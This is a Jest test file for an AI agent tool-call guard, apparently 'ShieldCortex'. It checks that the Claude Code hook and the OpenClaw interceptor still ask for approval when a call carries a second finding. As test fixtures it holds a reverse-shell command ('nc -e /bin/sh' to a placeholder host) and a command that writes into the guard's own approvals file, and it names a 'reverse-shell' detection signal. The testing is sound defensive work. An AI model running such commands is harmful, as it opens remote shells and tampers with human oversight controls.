/**
 * Two findings on one call (see guard-two-findings.test.ts) through the two
 * live surfaces: the Claude Code hook process and the OpenClaw interceptor.
 * Fixtures are text. Nothing in them is ever run.
 */
import { afterEach, beforeAll, beforeEach, describe, expect, it } from '@jest/globals';
import { spawnSync } from 'node:child_process';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import { requireFreshBuiltArtefacts } from '../../../__tests__/built-artefact-freshness.js';
import { createInterceptor, DEFAULT_CONFIG } from '../../../../plugins/openclaw/interceptor.js';
import { evaluateToolCall } from '../tool-action-guard.js';

const REPO = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '..', '..', '..', '..');
const words = (...w: string[]): string => w.join(' ');
const ORDINARY = words('git', 'push', '--force', 'origin', 'main');
const ORDINARY_2 = words('su' + 'do', 'systemctl', 'stop', 'nginx');
const PROMPT_ONLY = words('n' + 'c', '-e', '/bin/sh', 'h', '4444');
const FLOOR = words('echo {} >>', '~/.shieldcortex/approvals/guard-readiness-transitions.jsonl');

/** Entries that name the first finding: its signal, action or family. */
const ENTRIES = [['git-force-push'], ['force_push'], ['exec']];
const FIELDS = ['cmd', 'script', 'args', 'argv'];
const as = (field: string, command: string): unknown => (field === 'argv' ? command.split(' ') : command);

let home: string;
beforeEach(() => {
  home = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), 'sc-two-findings-')));
  fs.mkdirSync(path.join(home, '.shieldcortex'));
});
afterEach(() => { fs.rmSync(home, { recursive: true, force: true }); });

describe('the Claude Code hook', () => {
  beforeAll(() => requireFreshBuiltArtefacts({
    repoRoot: REPO,
    sources: [path.join(REPO, 'src/defence/iron-dome/tool-action-guard.ts')],
    artefacts: [path.join(REPO, 'dist/defence/iron-dome/tool-action-guard.js')],
  }));

  function hook(input: Record<string, unknown>, guard: Record<string, unknown>, tool = 'Bash'): string | undefined {
    const state = path.join(home, '.shieldcortex');
    fs.writeFileSync(path.join(state, 'config.json'), JSON.stringify({ actionGuard: { enabled: true, enforce: true, ...guard } }));
    const res = spawnSync(process.execPath, [path.join(REPO, 'scripts/pre-tool-hook.mjs')], {
      input: JSON.stringify({ tool_name: tool, tool_input: input, session_id: 'e'.repeat(32), cwd: home, permission_mode: 'default' }),
      encoding: 'utf8', timeout: 15_000,
      env: { PATH: '/usr/bin:/bin', HOME: home, USERPROFILE: home, SHIELDCORTEX_CONFIG_DIR: state, SHIELDCORTEX_DIST_ROOT: path.join(REPO, 'dist') },
    });
    expect(res.status).toBe(0);
    if (!res.stdout.trim()) return undefined;
    return (JSON.parse(res.stdout) as { hookSpecificOutput?: { permissionDecision?: string } }).hookSpecificOutput?.permissionDecision;
  }

  it.each(FIELDS)('an entry for the first finding: asks when %s holds a finding only a person answers', (field) => {
    for (const second of [PROMPT_ONLY, FLOOR]) {
      expect(hook({ command: ORDINARY, [field]: as(field, second) }, { autoApprove: ['git-force-push'] })).toBe('ask');
    }
  }, 60_000);

  it('every form of entry, and an MCP tool name', () => {
    for (const autoApprove of ENTRIES) {
      expect(hook({ command: ORDINARY, cmd: PROMPT_ONLY }, { autoApprove })).toBe('ask');
    }
    expect(hook({ command: ORDINARY, cmd: FLOOR }, { autoApprove: ['force_push'] }, 'mcp__host__run_command')).toBe('ask');
  }, 60_000);

  it('control: two ordinary findings are released by an entry for the first', () => {
    for (const autoApprove of ENTRIES) {
      expect(hook({ command: ORDINARY, cmd: ORDINARY_2 }, { autoApprove })).toBeUndefined();
    }
    expect(hook({ command: ORDINARY, cmd: ORDINARY_2 }, {})).toBe('ask');
  }, 60_000);

  it('advisory mode holds a self-protection finding and lets a prompt-only one run, as each does alone', () => {
    const advisory = { enforce: false };
    expect(hook({ command: ORDINARY, cmd: FLOOR }, advisory)).toBe('ask');
    expect(hook({ command: FLOOR }, advisory)).toBe('ask');
    expect(hook({ command: ORDINARY, cmd: PROMPT_ONLY }, advisory)).toBeUndefined();
    expect(hook({ command: PROMPT_ONLY }, advisory)).toBeUndefined();
  }, 60_000);
});

describe('the OpenClaw interceptor', () => {
  const pipeline = () => ({
    allowed: true,
    firewall: { result: 'ALLOW' as const, reason: '', threatIndicators: [] as string[], anomalyScore: 0, blockedPatterns: [] as string[] },
    trust: { score: 0.5 }, sensitivity: { level: 'INTERNAL' }, fragmentation: null, auditId: 1,
  });

  /** How often the approver was asked; it always says no. */
  async function asked(toolName: string, args: Record<string, unknown>, guard: Record<string, unknown>): Promise<number> {
    const i = createInterceptor({
      ...DEFAULT_CONFIG,
      logger: { info: () => {}, warn: () => {} },
      actionGuard: { ...DEFAULT_CONFIG.actionGuard, enabled: true, enforce: true, ...guard },
    } as never, pipeline as never, { evaluateToolCall: evaluateToolCall as never, maxPromptsPerMinute: 10_000 } as never);
    let n = 0;
    const call = i.handleToolCall({ toolName, arguments: args, requireApproval: async () => { n += 1; return false; } });
    await call.catch((e: Error) => { expect(e.message).toMatch(/denied by user/); });
    return n;
  }

  it.each(['Bash', 'exec', 'mcp__host__run_command'])('%s: an entry for the first finding does not release the second', async (tool) => {
    for (const autoApprove of ENTRIES.slice(0, 2)) {
      for (const field of FIELDS) {
        for (const second of [PROMPT_ONLY, FLOOR]) {
          expect({ autoApprove, field, second, n: await asked(tool, { command: ORDINARY, [field]: as(field, second) }, { autoApprove }) })
            .toEqual({ autoApprove, field, second, n: 1 });
        }
        expect({ field, n: await asked(tool, { command: ORDINARY, [field]: as(field, ORDINARY_2) }, { autoApprove }) }).toEqual({ field, n: 0 });
      }
    }
  });

  it('text typed through process: an entry for the verb does not release a finding in the text', async () => {
    const autoApprove = ['openclaw-process-mutate', 'execute_command', 'exec'];
    const typed = (data: string) => asked('process', { action: 'write', sessionId: 's1', data }, { autoApprove });
    expect(await typed(PROMPT_ONLY)).toBe(1);
    expect(await typed(FLOOR)).toBe(1);
    expect(await typed(ORDINARY)).toBe(0);
  });

  describe.each(['data', 'text', 'literal'])('prompt-only text typed through process in `%s`', (key) => {
    const args = { action: 'write', sessionId: 's1', [key]: PROMPT_ONLY };
    const SPAN = words('n' + 'c', '-e');
    const MATCHES = [{ signal: 'reverse-shell', span: SPAN }];
    const FIXED = new RegExp(`OpenClaw process ${key} payload is a command only an operator may approve \\[rule: reverse-shell; fix: [^"\\]]+\\]`);

    /** One call with no approver: the gateway log, the denial and the audit rows as written. */
    async function unattended(enforce: boolean) {
      const saved = process.env.SHIELDCORTEX_AUDIT_DIR;
      const dir = path.join(home, 'audit');
      process.env.SHIELDCORTEX_AUDIT_DIR = dir;
      try {
        const log: string[] = [];
        const i = createInterceptor({
          ...DEFAULT_CONFIG,
          logger: { info: (m: string) => { log.push(m); }, warn: (m: string) => { log.push(m); } },
          actionGuard: { ...DEFAULT_CONFIG.actionGuard, enabled: true, enforce },
        } as never, pipeline as never, { evaluateToolCall: evaluateToolCall as never } as never);
        const denial = await i.handleToolCall({ toolName: 'process', arguments: args }).then(() => null, (e: Error) => e.message);
        const rows = fs.readdirSync(dir).filter(f => /^realtime-.*\.jsonl$/.test(f))
          .flatMap(f => fs.readFileSync(path.join(dir, f), 'utf8').trim().split('\n'))
          .map(line => JSON.parse(line) as { tool: string; outcome: string; matches?: unknown });
        return { log, denial, rows: rows.map(({ tool, outcome, matches }) => ({ tool, outcome, matches })), verdict: evaluateToolCall('process', args) };
      } finally {
        if (saved === undefined) delete process.env.SHIELDCORTEX_AUDIT_DIR;
        else process.env.SHIELDCORTEX_AUDIT_DIR = saved;
      }
    }
    const shows = (texts: Array<string | null>) => texts.map(t => ({ fixed: FIXED.test(t ?? ''), text: (t ?? '').includes(SPAN) }));

    it('advisory: the warning has fixed wording, the verdict and the audit row have the exact match', async () => {
      const { log, denial, rows, verdict } = await unattended(false);
      expect(denial).toBeNull();
      expect(shows(log)).toEqual([{ fixed: true, text: false }]);
      expect(rows).toEqual([{ tool: 'process', outcome: 'warned', matches: MATCHES }]);
      expect(verdict.matches).toEqual(MATCHES);
    });

    it('no approver: the warning and the denial have fixed wording, the verdict and the audit row have the exact match', async () => {
      const { log, denial, rows, verdict } = await unattended(true);
      expect(shows([...log, denial])).toEqual([{ fixed: true, text: false }, { fixed: true, text: false }]);
      expect(rows).toEqual([{ tool: 'process', outcome: 'failure_denied', matches: MATCHES }]);
      expect(verdict.matches).toEqual(MATCHES);
    });

    it('the reason of the verdict has the same fixed wording', () => {
      const v = evaluateToolCall('process', args);
      expect({ decision: v.decision, signals: v.signals }).toEqual({ decision: 'require_approval', signals: ['openclaw-process-mutate', 'reverse-shell'] });
      expect(shows([v.reason])).toEqual([{ fixed: true, text: false }]);
    });
  });

  it('no approver, and a failure policy that allows: a self-protection finding is denied, also beside a rejected field', async () => {
    const runs = async (toolName: string, args: Record<string, unknown>): Promise<boolean> => {
      const i = createInterceptor({
        ...DEFAULT_CONFIG,
        failurePolicy: { ...DEFAULT_CONFIG.failurePolicy, high: 'allow' },
        logger: { info: () => {}, warn: () => {} },
        actionGuard: { ...DEFAULT_CONFIG.actionGuard, enabled: true, enforce: true },
      } as never, pipeline as never, { evaluateToolCall: evaluateToolCall as never } as never);
      return i.handleToolCall({ toolName, arguments: args }).then(() => true, () => false);
    };
    const typed = { action: 'write', sessionId: 's1' };
    expect(await runs('Bash', { command: FLOOR, surplus: 'x' })).toBe(false);
    expect(await runs('process', { ...typed, data: FLOOR })).toBe(false);
    expect(await runs('process', { ...typed, data: FLOOR, command: 'ls' })).toBe(false);
    expect(await runs('process', { ...typed, data: ORDINARY })).toBe(true);
  });

  it('advisory mode holds a self-protection finding and lets a prompt-only one run, as each does alone', async () => {
    const advisory = { enforce: false };
    expect(await asked('Bash', { command: ORDINARY, cmd: FLOOR }, advisory)).toBe(1);
    expect(await asked('Bash', { command: FLOOR }, advisory)).toBe(1);
    expect(await asked('Bash', { command: ORDINARY, cmd: PROMPT_ONLY }, advisory)).toBe(0);
    expect(await asked('Bash', { command: PROMPT_ONLY }, advisory)).toBe(0);
  });
});
